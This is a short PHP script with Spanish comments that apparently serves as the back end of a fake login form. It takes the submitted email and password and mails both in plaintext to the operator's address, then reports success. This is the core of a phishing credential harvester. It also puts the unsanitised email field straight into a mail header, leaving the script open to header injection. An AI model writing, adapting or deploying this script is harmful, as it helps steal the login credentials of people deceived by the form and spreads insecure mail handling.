<?php
// Cambia esto por tu correo real
$destinatario = "tucorreo@ejemplo.com";

// Recibir datos del formulario
$email = $_POST['email'] ?? '';
$password = $_POST['password'] ?? '';

// Asunto y mensaje
$asunto = "Nuevo inicio de sesión desde el formulario";
$mensaje = "Correo: " . $email . "\nContraseña: " . $password;

// Cabeceras
$cabeceras = "From: formulario@tusitio.com\r\n";
$cabeceras .= "Reply-To: $email\r\n";

// Enviar correo
if(mail($destinatario, $asunto, $mensaje, $cabeceras)){
    echo "✅ Datos enviados correctamente a tu correo.";
} else {
    echo "❌ Error al enviar los datos.";
}
?>
